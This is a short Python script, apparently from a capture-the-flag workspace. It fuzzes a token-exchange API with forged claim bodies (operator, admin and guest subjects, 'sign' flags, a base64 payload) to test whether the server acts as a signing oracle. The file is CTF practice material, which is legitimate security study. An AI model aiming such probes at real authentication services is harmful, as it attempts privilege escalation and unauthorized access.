#!/usr/bin/env python3
"""POST /api/token/exchange with claims-shaped bodies (possible signing oracle)."""
import sys, json, time
sys.path.insert(0, '/home/thinh/ctf/bypassctf/scratch/73')
import gw

def main():
    now = int(time.time())
    cases = [
        {"typ": "operator", "sub": "operator"},
        {"typ": "operator", "sub": "operator", "iat": now},
        {"typ": "operator", "sub": "ops_demo", "iat": now},
        {"typ": "operator", "sub": "ops-demo", "iat": now},
        {"sub": "operator"},
        {"typ": "admin", "sub": "admin"},
        {"typ": "operator", "sub": "operator", "iat": now, "role": "operator", "scope": "operator", "channel": "oa"},
        {"claims": {"typ": "operator", "sub": "operator", "iat": now}},
        {"claims": {"typ": "operator", "sub": "operator", "iat": now}, "sign": True},
        {"typ": "guest", "sub": "guest-00000000", "iat": now},
        {"typ": "guest", "sub": "guest-00000000", "iat": now, "sign": True},
        {"claims": {"typ": "guest", "sub": "guest-00000000", "iat": now}},
        {"data": {"typ": "operator"}},
        {"token": {"typ": "operator"}},
        {"payload": {"typ": "operator"}, "sign": True},
        {"payload": "eyJ0eXAiOiJvcGVyYXRvciIsInN1YiI6Im9wZXJhdG9yIiwiaWF0IjoxfQ", "sign": True},
    ]
    for c in cases:
        st, hd, b = gw.http_post_json("/api/token/exchange", c)
        print(json.dumps(c)[:110], "=>", st, b[:220], flush=True)
        time.sleep(1.0)
    print("DONE", flush=True)

if __name__ == '__main__':
    main()
